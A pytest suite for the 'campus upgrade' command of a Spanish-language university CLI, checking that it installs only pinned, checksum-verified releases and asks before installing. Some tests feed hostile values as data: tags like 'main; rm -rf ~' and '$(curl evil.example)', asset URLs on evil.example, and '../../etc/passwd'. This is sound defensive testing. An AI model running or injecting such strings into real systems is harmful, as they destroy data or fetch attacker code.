"""`campus upgrade`: the program, not the Campus data.

uv and the release API are faked here: no test installs anything, runs a real update or touches
the network. What is checked is the decision (what would be installed, or why not), the exact
argv it would run, and that nothing is written unless someone asked for it.
"""

from __future__ import annotations

import json
import subprocess
import sys
from pathlib import Path

import pytest

from campus_usc import __version__, app, plano, sources, store, style, upgrade

SHA = "0123456789abcdef0123456789abcdef01234567"
INSTALADA = __version__  # what this checkout is


def _carpeta(version: str) -> Path:
    """Where a version's verified files live (the fixture points this at a tmp folder)."""
    from campus_usc import artefactos

    return artefactos.carpeta(version)


def _keep(version: str) -> Path:
    """Leave a version's files as an earlier install would: enough to go back offline."""
    folder = _carpeta(version)
    folder.mkdir(parents=True, exist_ok=True)
    (folder / "constraints.txt").write_text("# constraints\n", encoding="utf-8")
    (folder / f"campus_usc-{version}-py3-none-any.whl").write_text("wheel", encoding="utf-8")
    return folder


# --- the fakes -------------------------------------------------------------------------------


class Uv:
    """A uv that only answers: it remembers every argv and never runs anything."""

    def __init__(self, tools: str, install_rc: int = 0, said: str = "") -> None:
        self.tools = tools
        self.install_rc = install_rc
        self.said = said
        self.calls: list[list[str]] = []

    def __call__(self, argv: list[str], timeout: float) -> subprocess.CompletedProcess[str]:
        self.calls.append(list(argv))
        if argv[1:3] == ["tool", "dir"]:
            return subprocess.CompletedProcess(argv, 0, self.tools + "\n", "")
        return subprocess.CompletedProcess(argv, self.install_rc, "", self.said)

    @property
    def installs(self) -> list[list[str]]:
        return [call for call in self.calls if call[1:3] == ["tool", "install"]]


# The wheel each piece publishes, as `ci/distribucion.py` names it.
WHEELS = {
    "campus-usc": "campus_usc-{v}-py3-none-any.whl",
    "campus-usc-core": "campus_usc_core-{v}-py3-none-any.whl",
    "mcp-usc": "mcp_usc-{v}-py3-none-any.whl",
    "campus-usc-horarios": "campus_usc_horarios-{v}-py3-none-any.whl",
}


def fake_release(version: str, commit: str = SHA) -> tuple[dict, dict[str, bytes]]:
    """A GitHub release answer *and* the bytes its assets serve.

    The manifest is the real shape `ci/distribucion.py` writes: esquema, versión, ref, commit,
    paquetes y el sha256 de cada fichero. `extra` and `drop` let a test make it wrong on purpose.
    """

    import hashlib

    tag = f"v{version}"
    bodies: dict[str, bytes] = {
        plantilla.format(v=version): f"{name} {version}".encode()
        for name, plantilla in WHEELS.items()
    }
    bodies["constraints.txt"] = f"# constraints {version}\n".encode()
    manifest = {
        "esquema": 1,
        "version": version,
        "ref": tag,
        "commit": commit,
        "python": ">=3.11",
        "paquetes": {
            name: {"wheel": plantilla.format(v=version), "extras": []}
            for name, plantilla in WHEELS.items()
        },
        "ficheros": {name: hashlib.sha256(body).hexdigest() for name, body in bodies.items()},
    }
    return manifest, bodies


def release(
    tag: str,
    *,
    prerelease: bool = False,
    draft: bool = False,
    commit: str = SHA,
    manifest: dict | None = None,
    extra: dict[str, bytes] | None = None,
    drop: tuple[str, ...] = (),
    lie: str = "",
) -> dict:
    """One release of the answer, with the assets (and the bytes) of a real one."""
    version = tag[1:] if tag.startswith("v") else tag
    default, bodies = fake_release(version, commit)
    bodies.update(extra or {})
    for name in drop:
        bodies.pop(name, None)
    built = manifest if manifest is not None else default
    import hashlib
    import json

    if manifest is not None:
        # A hand-made manifest still has to describe the files it is served with.
        built = {**manifest}
        built["version"] = version
        built.setdefault("ref", tag)
        built["commit"] = manifest.get("commit", commit)
        built.setdefault("ficheros", {})
        built["ficheros"] = {
            name: hashlib.sha256(body).hexdigest() for name, body in bodies.items()
        }
        built.setdefault("paquetes", default["paquetes"])
    bodies["artefactos.json"] = json.dumps(built).encode()
    # `SHA256SUMS`, as `ci/distribucion.py` writes it: every file but itself, `sha256sum -c`.
    bodies["SHA256SUMS"] = (
        "\n".join(
            f"{'0' * 64 if name == lie else hashlib.sha256(body).hexdigest()}  {name}"
            for name, body in sorted(bodies.items())
        )
        + "\n"
    ).encode()
    for name in drop:  # a release that does not publish them at all
        bodies.pop(name, None)
    assets = [
        {
            "name": name,
            "browser_download_url": f"{upgrade.ASSETS}{tag}/{name}",
        }
        for name in sorted(bodies)
    ]
    return {
        "tag_name": tag,
        "prerelease": prerelease,
        "draft": draft,
        "assets": assets,
        "_bodies": bodies,
    }


def serve(
    monkeypatch,
    releases: list[dict],
    *,
    sha: str = SHA,
    annotated: bool = False,
    offline: str | None = None,
) -> dict[str, bytes]:
    """Answer the GitHub calls the way GitHub would (or not answer at all).

    Downloads are faked too: `upgrade._download` is what fetches an asset, so nothing here can
    reach the network. The bytes of every release are collected and returned.
    """

    bodies: dict[str, bytes] = {}
    for item in releases:
        bodies.update(item.pop("_bodies", {}))

    def _json(url: str, timeout: float):
        if offline is not None:
            raise upgrade.UpgradeError(offline)
        if "/releases" in url:
            return releases
        if "/git/ref/tags/" in url:
            return {"object": {"sha": sha, "type": "tag" if annotated else "commit"}}
        if "/git/tags/" in url:
            return {"object": {"sha": sha, "type": "commit"}}
        raise AssertionError(f"URL inesperada: {url}")

    def _download(url: str, timeout: float = 0.0, limit: int = 0) -> bytes:
        name = url.rsplit("/", 1)[-1]
        if name not in bodies:
            raise upgrade.UpgradeError(f"La release no publica {name}: no he instalado nada.")
        return bodies[name]

    monkeypatch.setattr(upgrade, "_json", _json)
    monkeypatch.setattr(upgrade, "_download", _download)
    return bodies


def _run(capsys, *argv: str) -> tuple[int, str, str]:
    """`campus <argv>`, with its exit code and both streams."""
    with pytest.raises(SystemExit) as exit_info:
        app.main(list(argv))
    captured = capsys.readouterr()
    return int(exit_info.value.code or 0), captured.out, captured.err


@pytest.fixture(autouse=True)
def _terminal(monkeypatch, tmp_path):
    monkeypatch.setenv("NO_COLOR", "1")
    monkeypatch.setenv("COLUMNS", "100")
    # Nunca la carpeta de datos real: los artefactos verificados de una versión van a un temporal.
    monkeypatch.setenv("CAMPUS_ARTEFACTOS", str(tmp_path / "datos"))
    # CI exports UV_TOOL_DIR (setup-uv and the installer do): honoring it is right, so the tests
    # that say where uv keeps its tools start from a clean environment.
    monkeypatch.delenv("UV_TOOL_DIR", raising=False)
    style.caps.reset()
    yield
    style.caps.reset()


@pytest.fixture
def uv(monkeypatch, tmp_path):
    """A copy installed with uv tool: no extra parts, uv on PATH, nobody at the keyboard."""
    fake = Uv(tools=str(tmp_path / "uv-tools"))
    monkeypatch.setattr(upgrade, "_run", fake)
    monkeypatch.setattr(upgrade, "uv_path", lambda: "/usr/bin/uv")
    monkeypatch.setattr(upgrade, "checkout_root", lambda: None)
    monkeypatch.setattr(upgrade, "extras_installed", lambda: ())
    monkeypatch.setattr(upgrade, "interactive", lambda: False)
    monkeypatch.setattr(upgrade, "mutable_dependencies", lambda: ())
    monkeypatch.setattr(sys, "prefix", str(tmp_path / "uv-tools" / "campus-usc"))
    return fake


@pytest.fixture
def extras(monkeypatch):
    monkeypatch.setattr(upgrade, "extras_installed", lambda: ("horarios", "navegador"))


# --- what it says, without touching anything --------------------------------------------------


def test_comprobar_says_both_versions_and_installs_nothing(uv, monkeypatch, capsys):
    serve(monkeypatch, [release("v1.2.0")])
    code, output, errors = _run(capsys, "upgrade", "--comprobar")
    assert code == 0 and uv.installs == []
    assert "campus 0.11.0" in output and "campus 1.2.0" in output
    assert "commit 0123456" in output  # the fixed commit is shown, not a guess
    assert errors == "" and "campus upgrade --si" in output


def test_without_internet_it_says_so_and_does_not_guess(uv, monkeypatch, capsys):
    """Offline is not «then there are no releases»: that fallback would install from main."""
    serve(monkeypatch, [], offline="No pude consultar si hay una versión nueva (¿sin internet?).")
    code, output, errors = _run(capsys, "upgrade", "--si")
    assert code == 1 and uv.installs == []
    assert "sin internet" in errors and "campus 0.11.0" in output


def test_there_are_no_published_versions_yet_and_it_says_that(uv, monkeypatch, capsys):
    """Today's state of the repo: no stable release, and no branch to fall back to."""
    serve(monkeypatch, [])
    code, output, _ = _run(capsys, "upgrade", "--comprobar")
    assert code == 0 and uv.installs == []
    assert "no hay ninguna versión estable publicada" in output
    assert "Nada que instalar todavía" in output and "instalador" in output


def test_a_version_that_is_not_ours_never_becomes_a_reference(uv, monkeypatch, capsys):
    """A tag with a shell command in it is ignored, not installed."""
    serve(monkeypatch, [release("main; rm -rf ~"), release("$(curl evil.example)")])
    code, output, _ = _run(capsys, "upgrade", "--comprobar")
    assert code == 0 and uv.installs == []
    assert "no hay ninguna versión estable publicada" in output


def test_the_url_is_built_here_and_never_read_from_the_answer(uv, extras, monkeypatch, capsys):
    """Only our releases page is a source: an asset hosted elsewhere is not an asset."""
    hostile = release("v1.4.0")
    for asset in hostile["assets"]:
        asset["browser_download_url"] = f"https://evil.example/{asset['name']}"
    serve(monkeypatch, [hostile])
    seen: list[str] = []
    real = upgrade._download

    def recording(url: str, timeout: float = 0.0, limit: int = 0) -> bytes:
        seen.append(url)
        return real(url, timeout, limit)

    monkeypatch.setattr(upgrade, "_download", recording)
    code, output, errors = _run(capsys, "upgrade", "--si")
    assert code == 1 and uv.installs == []
    assert seen == []  # ni siquiera se intentó bajar nada de fuera
    assert "evil.example" not in output + errors
    assert "no la instalo por mi cuenta" in errors


def test_checksums_that_disagree_with_the_manifest_install_nothing(uv, extras, monkeypatch, capsys):
    """SHA256SUMS es la segunda opinión: si no dice lo mismo, no hay instalación."""

    wheel = WHEELS["campus-usc-core"].format(v="1.4.0")
    serve(monkeypatch, [release("v1.4.0", lie=wheel)])
    code, _, errors = _run(capsys, "upgrade", "--si")
    assert code == 1 and uv.installs == []
    assert "no la instalo por mi cuenta" in errors


def test_without_checksums_nothing_is_installed(uv, extras, monkeypatch, capsys):
    """Una release sin SHA256SUMS no permite comprobar el manifiesto: no se instala."""

    serve(monkeypatch, [release("v1.4.0", drop=("SHA256SUMS",))])
    code, _, errors = _run(capsys, "upgrade", "--si")
    assert code == 1 and uv.installs == []
    assert "no la instalo por mi cuenta" in errors


def test_an_annotated_tag_is_followed_to_its_commit(monkeypatch):
    serve(monkeypatch, [release("v1.2.0")], annotated=True)
    release_found = upgrade.published().release
    assert release_found is not None
    assert release_found.ref == SHA and release_found.pinned is True


def test_when_the_commit_cannot_be_read_there_is_no_reference(monkeypatch):
    """A tag is a name and a name can move: without its commit it is not a reference."""

    def _json(url: str, timeout: float):
        if "/releases" in url:
            return [release("v1.2.0")]
        return None  # the tag lookup has nothing to say

    monkeypatch.setattr(upgrade, "_json", _json)
    release_found = upgrade.published().release
    assert release_found is not None
    assert release_found.ref == "" and release_found.pinned is False


def test_a_failure_reading_the_tag_is_not_a_reason_to_install(uv, monkeypatch, capsys):
    """The release list arrives but the tag cannot be verified: report it, install nothing."""

    def _json(url: str, timeout: float):
        if "/releases" in url:
            return [release("v1.2.0")]
        raise upgrade.UpgradeError("GitHub no contestó al mirar la etiqueta.")

    monkeypatch.setattr(upgrade, "_json", _json)
    code, output, errors = _run(capsys, "upgrade", "--si")
    assert code == 1 and uv.installs == []
    assert "no pude verificar su commit" in output and "no la instalo" in errors


# --- what it refuses to do --------------------------------------------------------------------


def test_a_development_checkout_is_never_updated_by_itself(monkeypatch, tmp_path, capsys):
    checkout = tmp_path / "repo"
    (checkout / "src" / "campus_usc").mkdir(parents=True)
    (checkout / ".git").mkdir()
    (checkout / "pyproject.toml").write_text("[project]\n", encoding="utf-8")
    calls: list[list[str]] = []

    def _fake_run(argv, timeout):
        calls.append(argv)
        return subprocess.CompletedProcess(argv, 0, "", "")

    monkeypatch.setattr(upgrade, "_run", _fake_run)
    monkeypatch.setattr(upgrade, "uv_path", lambda: "/usr/bin/uv")
    monkeypatch.setattr(upgrade, "checkout_root", lambda: checkout)
    monkeypatch.setattr(upgrade, "extras_installed", lambda: ())
    monkeypatch.setattr(upgrade, "interactive", lambda: True)
    serve(monkeypatch, [release("v1.2.0")])

    code, output, errors = _run(capsys, "upgrade", "--si")
    assert code == 1 and calls == []
    assert "checkout de desarrollo" in output and "git pull" in output
    assert "checkout" in errors


def test_a_pip_install_is_not_updated_either(uv, monkeypatch, tmp_path, capsys):
    monkeypatch.setattr(sys, "prefix", str(tmp_path / "otro-prefijo"))
    serve(monkeypatch, [release("v1.2.0")])
    code, output, errors = _run(capsys, "upgrade", "--si")
    assert code == 1 and uv.installs == []
    assert "pip" in errors and "instalador" in output


def test_without_uv_it_says_what_is_missing(uv, monkeypatch, capsys):
    monkeypatch.setattr(upgrade, "uv_path", lambda: None)
    serve(monkeypatch, [release("v1.2.0")])
    code, _, errors = _run(capsys, "upgrade", "--si")
    assert code == 1 and uv.installs == []
    assert "uv" in errors


def test_before_the_first_version_only_preliminaries_are_reported(uv, monkeypatch, capsys):
    serve(monkeypatch, [release("v1.1.0-rc1", prerelease=True)])
    code, output, errors = _run(capsys, "upgrade", "--si")
    assert code == 1 and uv.installs == []
    assert "preliminar" in output
    assert upgrade.shown("1.1.0", (), _carpeta("1.1.0")) in output
    assert "preliminar" in errors


# --- asking, and what is written -------------------------------------------------------------


def test_asking_and_saying_no_changes_nothing(uv, monkeypatch, capsys):
    monkeypatch.setattr(upgrade, "interactive", lambda: True)
    monkeypatch.setattr("builtins.input", lambda prompt: "n")
    serve(monkeypatch, [release("v1.2.0")])
    code, output, _ = _run(capsys, "upgrade")
    assert code == 0 and uv.installs == []
    assert "No he cambiado nada" in output


def test_saying_yes_runs_the_installer_command_without_a_shell(uv, extras, monkeypatch, capsys):
    monkeypatch.setattr(upgrade, "interactive", lambda: True)
    monkeypatch.setattr("builtins.input", lambda prompt: "s")
    serve(monkeypatch, [release("v1.2.0")])
    code, output, _ = _run(capsys, "upgrade")
    assert code == 0
    assert uv.installs == [
        upgrade.command("/usr/bin/uv", "1.2.0", ("horarios", "navegador"), _carpeta("1.2.0"))
    ]
    assert uv.installs[0][-1] == "campus-usc[horarios,navegador]==1.2.0"  # sin rama ni commit
    assert "--constraint" in uv.installs[0] and "--find-links" in uv.installs[0]
    assert "Actualizado a campus 1.2.0" in output


def test_without_a_terminal_it_does_not_install_and_says_how(uv, monkeypatch, capsys):
    monkeypatch.setattr(upgrade, "interactive", lambda: False)
    serve(monkeypatch, [release("v1.2.0")])
    code, output, errors = _run(capsys, "upgrade")
    assert code == 1 and uv.installs == []
    assert "No hay terminal" in errors
    assert "campus upgrade --si" in output


def test_asking_for_the_state_never_installs_on_its_own(uv, monkeypatch, capsys):
    """`campus upgrade --json` in a terminal is a report, not a silent install."""
    monkeypatch.setattr(upgrade, "interactive", lambda: True)
    serve(monkeypatch, [release("v1.2.0")])
    code, output, errors = _run(capsys, "upgrade", "--json")
    payload = json.loads(output)
    assert code == 1 and uv.installs == []
    assert payload["actualizable"] is True and payload["instalado"] == "0.11.0"
    assert payload["publicado"] == "1.2.0" and payload["canal"] == "versiones"
    assert payload["motivo"] and "--si" in errors


def test_si_updates_without_asking(uv, monkeypatch, capsys):
    monkeypatch.setattr(upgrade, "interactive", lambda: True)
    monkeypatch.setattr("builtins.input", lambda prompt: pytest.fail("preguntó"))
    serve(monkeypatch, [release("v1.2.0")])
    code, _, _ = _run(capsys, "upgrade", "--si")
    assert code == 0 and len(uv.installs) == 1


def test_already_up_to_date_writes_nothing(uv, monkeypatch, capsys):
    serve(monkeypatch, [release(f"v{INSTALADA}")])
    code, output, errors = _run(capsys, "upgrade", "--si")
    assert code == 0 and uv.installs == [] and errors == ""
    assert "Ya tienes la última versión publicada" in output


def test_an_older_published_version_does_not_downgrade(uv, monkeypatch, capsys):
    serve(monkeypatch, [release("v0.10.0")])
    code, output, _ = _run(capsys, "upgrade", "--si")
    assert code == 0 and uv.installs == []
    assert "va por delante" in output


def test_without_a_stable_release_nothing_is_installed(uv, monkeypatch, capsys, extras):
    """The review's rule: no branch, no mutable reference, nothing installed on its own."""
    monkeypatch.setattr(upgrade, "interactive", lambda: True)
    monkeypatch.setattr("builtins.input", lambda prompt: pytest.fail("preguntó"))
    serve(monkeypatch, [])
    code, output, errors = _run(capsys, "upgrade", "--si")
    assert code == 1 and uv.installs == []
    assert "Nada que instalar todavía" in output and "main, que se mueve" in errors
    assert "archive/" not in output  # ni se ofrece: no hay nada fijo que instalar


def test_a_release_without_a_commit_is_only_offered_by_hand(uv, monkeypatch, capsys):
    """Published but unpinnable: reported with the command, never run."""

    def _json(url: str, timeout: float):
        if "/releases" in url:
            return [release("v1.2.0")]
        return None

    monkeypatch.setattr(upgrade, "_json", _json)
    code, output, errors = _run(capsys, "upgrade", "--si")
    assert code == 1 and uv.installs == []
    assert "sin verificar" in output and "puede moverse" in output
    manual = upgrade.shown("1.2.0", (), _carpeta("1.2.0"))
    assert manual in output  # the manual command, as text
    assert manual not in errors
    assert "no pude verificar" in errors


# --- when uv fails ---------------------------------------------------------------------------


def test_a_failed_install_says_what_uv_said_and_how_to_go_back(uv, monkeypatch, capsys):
    uv.install_rc = 1
    uv.said = "\x1b[31mno se pudo descargar\x1b[0m"
    monkeypatch.setattr(upgrade, "interactive", lambda: False)
    folder = _keep(INSTALADA)  # los ficheros de la versión que está instalada siguen aquí
    serve(monkeypatch, [release("v1.2.0")])
    code, _, errors = _run(capsys, "upgrade", "--si")
    assert code == 1
    assert "no se pudo descargar" in errors
    assert "\x1b" not in errors  # uv's text is data: its escapes never reach the terminal
    assert upgrade.shown(INSTALADA, (), folder) in errors  # back to what was installed


def test_a_failure_with_a_pinned_release_still_says_how_to_go_back(uv, monkeypatch, capsys):
    uv.install_rc = 2
    monkeypatch.setattr(upgrade, "interactive", lambda: False)
    folder = _keep(INSTALADA)
    serve(monkeypatch, [release("v1.2.0")])
    code, _, errors = _run(capsys, "upgrade", "--si")
    assert code == 1 and "reinstala lo que tenías" in errors
    assert upgrade.shown(INSTALADA, (), folder) in errors


# --- the shapes for programs -------------------------------------------------------------------


def test_plano_is_one_line_per_fact(uv, monkeypatch, capsys):
    serve(monkeypatch, [release("v1.2.0")])
    code, output, _ = _run(capsys, "upgrade", "--comprobar", "--plano")
    lines = output.splitlines()
    assert code == 0 and lines[0] == plano.UNTRUSTED
    rows = [line.split("\t") for line in lines[1:]]
    assert rows[0] == ["instalado", "0.11.0", "uv-tool"]
    assert ["disponible", "1.2.0"] in [row[:2] for row in rows]
    assert ["fijada", "1"] in [row[:2] for row in rows]
    assert "\x1b" not in output


def test_json_is_lean_and_says_what_would_be_installed(uv, monkeypatch, capsys):
    serve(monkeypatch, [release("v1.2.0")])
    code, output, _ = _run(capsys, "upgrade", "--comprobar", "--json")
    payload = json.loads(output)
    assert code == 0
    assert payload["objetivo"] == "campus-usc==1.2.0"
    assert payload["fijada"] is True and payload["actualizable"] is True
    assert payload["actualizado"] is False and payload["al_dia"] is False
    assert "\n" not in output.strip()  # one line, as the other --json


def test_json_after_updating_says_so(uv, monkeypatch, capsys):
    monkeypatch.setattr(upgrade, "interactive", lambda: False)
    serve(monkeypatch, [release("v1.2.0")])
    code, output, _ = _run(capsys, "upgrade", "--si", "--json")
    payload = json.loads(output)
    assert code == 0 and payload["actualizado"] is True and payload["version"] == "1.2.0"


def test_meta_wraps_the_payload_and_never_changes_it(uv, monkeypatch, capsys):
    """`upgrade --json --meta` lleva el mismo sobre que el resto de comandos con JSON."""

    serve(monkeypatch, [release("v1.2.0")])
    code_plain, plain, _ = _run(capsys, "upgrade", "--comprobar", "--json")
    code_meta, wrapped, _ = _run(capsys, "upgrade", "--comprobar", "--json", "--meta")

    assert code_meta == code_plain
    answer = json.loads(wrapped)
    assert sorted(answer) == ["datos", "meta"]
    assert answer["datos"] == json.loads(plain)
    assert answer["meta"]["ok"] is True
    assert answer["meta"]["identity_error"] is None


def test_meta_says_ok_false_when_there_is_no_answer(uv, monkeypatch, capsys):
    """Sin red no hay respuesta que dar: el sobre lo dice en vez de callarse."""

    serve(monkeypatch, [], offline="sin internet")
    code, wrapped, _ = _run(capsys, "upgrade", "--comprobar", "--json", "--meta")
    answer = json.loads(wrapped)
    assert code == 1
    assert answer["meta"]["ok"] is False
    assert answer["datos"]["instalado"] == "0.11.0"


def test_json_offline_still_says_what_you_have(uv, monkeypatch, capsys):
    serve(monkeypatch, [], offline="No pude consultar si hay una versión nueva (¿sin internet?).")
    code, output, errors = _run(capsys, "upgrade", "--comprobar", "--json")
    payload = json.loads(output)
    assert code == 1 and payload["instalado"] == "0.11.0"
    assert payload["actualizable"] is False and "internet" in payload["motivo"]
    assert "internet" in errors


# --- the reference is never built from untrusted text -------------------------------------------


def test_only_a_published_version_is_ever_executed():
    """Neither a branch nor a commit: what runs installs an exact version from its files."""
    argv = upgrade.command("/usr/bin/uv", "1.2.0", ("horarios",))
    assert argv[-1] == "campus-usc[horarios]==1.2.0"
    assert "archive/" not in " ".join(argv) and SHA not in " ".join(argv)
    for unusable in (upgrade.MAIN, SHA, "vv", ""):
        with pytest.raises(upgrade.UpgradeError):
            upgrade.command("/usr/bin/uv", unusable, ())


def test_the_internal_pieces_that_still_come_from_main_are_reported(uv, monkeypatch, capsys):
    """Packaging debt: reported, so nobody believes the install is reproducible yet."""
    monkeypatch.setattr(
        upgrade, "mutable_dependencies", lambda: ("campus-usc-core", "campus-usc-horarios")
    )
    serve(monkeypatch, [release("v1.2.0")])
    _, output, _ = _run(capsys, "upgrade", "--comprobar")
    assert "campus-usc-core" in output and "byte a byte" in output
    _, output, _ = _run(capsys, "upgrade", "--comprobar", "--json")
    assert json.loads(output)["piezas_mutables"] == ["campus-usc-core", "campus-usc-horarios"]


def test_with_fixed_dependencies_nothing_is_said_about_them(uv, monkeypatch, capsys):
    serve(monkeypatch, [release("v1.2.0")])
    _, output, _ = _run(capsys, "upgrade", "--comprobar")
    assert "byte a byte" not in output


def test_only_a_version_is_an_acceptable_target():
    for bad in ("main; rm -rf ~", "v1.2.0.zip", "../../etc/passwd", "", "refs/heads/otra", SHA):
        with pytest.raises(upgrade.UpgradeError):
            upgrade.target(bad, ())
    assert upgrade.target("1.2.0", ("horarios",)) == "campus-usc[horarios]==1.2.0"
    assert upgrade.target("1.2.0", ()) == "campus-usc==1.2.0"


def test_the_rollback_installs_the_kept_files_or_says_it_cannot():
    found = upgrade.Installation("uv-tool", "0.11.0", ("horarios",), "/usr/bin/uv")
    published = upgrade.Published(upgrade.Release("1.2.0", "v1.2.0", SHA, True))
    assert upgrade.rollback(found, published) is None  # no quedan ficheros de 0.11.0
    folder = _keep("0.11.0")
    back = upgrade.rollback(found, published)
    assert back == upgrade.shown("0.11.0", ("horarios",), folder)
    assert "--find-links" in back and "archive/" not in back


def test_the_api_of_another_origin_is_never_asked():
    with pytest.raises(upgrade.UpgradeError):
        upgrade._json("https://evil.example/releases", timeout=1)


# --- how it knows where uv keeps its tools -----------------------------------------------------


def test_uv_tool_dir_in_the_environment_wins_and_uv_is_not_asked(monkeypatch, tmp_path):
    monkeypatch.setenv("UV_TOOL_DIR", str(tmp_path / "tools"))
    monkeypatch.setattr(upgrade, "_run", lambda argv, timeout: pytest.fail("llamó a uv"))
    assert upgrade.tools_dir("/usr/bin/uv") == tmp_path / "tools"


def test_when_uv_does_not_answer_the_usual_folder_is_used(monkeypatch, tmp_path):
    monkeypatch.delenv("UV_TOOL_DIR", raising=False)
    monkeypatch.setattr(
        upgrade,
        "_run",
        lambda argv, timeout: subprocess.CompletedProcess(argv, 1, "", "sin permiso"),
    )
    found = upgrade.tools_dir("/usr/bin/uv")
    assert found == upgrade._default_tools_dir() and found.name == "tools"


def test_a_copy_inside_the_uv_tool_dir_is_uv_tool(monkeypatch, tmp_path):
    """`UV_TOOL_DIR` decides, as it does for uv itself: CI exports it, and this broke there."""
    tools = tmp_path / "dir-de-uv"
    monkeypatch.setenv("UV_TOOL_DIR", str(tools))
    monkeypatch.setattr(upgrade, "_run", lambda argv, timeout: pytest.fail("llamó a uv"))
    monkeypatch.setattr(upgrade, "checkout_root", lambda: None)
    monkeypatch.setattr(upgrade, "extras_installed", lambda: ())
    monkeypatch.setattr(sys, "prefix", str(tools / "campus-usc"))
    assert upgrade.installation().kind == "uv-tool"
    monkeypatch.setattr(sys, "prefix", str(tmp_path / "outro-sitio"))
    assert upgrade.installation().kind == "pip"


# --- the plan ---------------------------------------------------------------------------------


@pytest.mark.parametrize(
    ("mine", "theirs", "action"),
    [
        ("0.11.0", "1.2.0", "release"),
        ("0.11.0", "1.0.0", "release"),
        ("1.2.0", "1.2.0", "none"),
        ("1.3.0", "1.2.0", "none"),
    ],
)
def test_the_plan_compares_versions_numerically(mine, theirs, action):
    found = upgrade.Installation("uv-tool", mine, (), "/usr/bin/uv")
    published = upgrade.Published(upgrade.Release(theirs, f"v{theirs}", SHA, True))
    assert upgrade.plan_for(found, published).action == action


def test_without_versions_there_is_no_plan_to_install():
    found = upgrade.Installation("uv-tool", "0.11.0", (), "/usr/bin/uv")
    plan = upgrade.plan_for(found, upgrade.Published())
    assert plan.action == "main" and plan.ref == "" and plan.installs is False
    preliminary = upgrade.Published(None, upgrade.Release("1.2.0", "v1.2.0-rc1"))
    assert upgrade.plan_for(found, preliminary).action == "preliminary"


def test_a_release_without_a_verifiable_manifest_is_not_installable():
    found = upgrade.Installation("uv-tool", "0.11.0", (), "/usr/bin/uv")
    unpinned = upgrade.Published(upgrade.Release("1.2.0", "v1.2.0", "", False))
    plan = upgrade.plan_for(found, unpinned)
    assert plan.action == "release" and plan.pinned is False and plan.installs is False
    manifest = {"esquema": 1, "version": "1.2.0", "ficheros": {}, "paquetes": {}}
    pinned = upgrade.Published(upgrade.Release("1.2.0", "v1.2.0", SHA, True, manifest=manifest))
    assert upgrade.plan_for(found, pinned).installs is True


def test_a_dev_version_is_compared_by_its_numbers():
    """A «0.2.0.dev1» never crashes the comparison: it counts as 0.2.0."""
    found = upgrade.Installation("uv-tool", "1.2.0.dev1", (), "/usr/bin/uv")
    published = upgrade.Published(upgrade.Release("1.2.0", "v1.2.0", SHA, True))
    assert upgrade.plan_for(found, published).action == "none"


def test_a_draft_is_never_offered(monkeypatch):
    serve(monkeypatch, [release("v1.9.0", draft=True)])
    assert upgrade.published().release is None


# --- it is the program, not the Campus data ----------------------------------------------------


def test_the_help_explains_the_difference_with_actualizar(capsys):
    code, output, _ = _run(capsys, "ayuda")
    assert code == 0
    line = next(line for line in output.splitlines() if "upgrade" in line)
    assert "programa" in line and "campus actualizar" in line


def test_the_alias_works(uv, monkeypatch, capsys):
    serve(monkeypatch, [])
    code, output, _ = _run(capsys, "actualizar-programa", "--comprobar")
    assert code == 0 and "Actualizar programa" in output


def test_actualizar_still_brings_the_campus_data(monkeypatch, capsys):
    """The data command is untouched: it asks the Campus, not GitHub."""
    asked: list[str] = []

    def fetch(keys, quiet=False):
        asked.extend(keys)
        return {key: sources.Result(key, error="sin red") for key in keys}

    monkeypatch.setattr(sources, "fetch_now", fetch)
    store.write("perfil", {"fullname": "Ana Proba"})
    store.write("cursos", [])
    code, _, _ = _run(capsys, "actualizar")
    assert code == 1  # every source failed, but it did try
    assert "pendientes" in asked and "notificaciones" in asked


def test_the_help_lists_it_but_not_its_alias(capsys):
    code, output, _ = _run(capsys, "ayuda")
    assert code == 0 and "upgrade" in output
    assert "actualizar-programa" not in output  # aliases work, but are not listed


def test_the_command_is_registered_once():
    commands = app._commands()
    assert [command.name for command in commands].count("upgrade") == 1
    command = next(command for command in commands if command.name == "upgrade")
    assert command.aliases == ("actualizar-programa",)
    assert Path(upgrade.__file__).name == "upgrade.py"
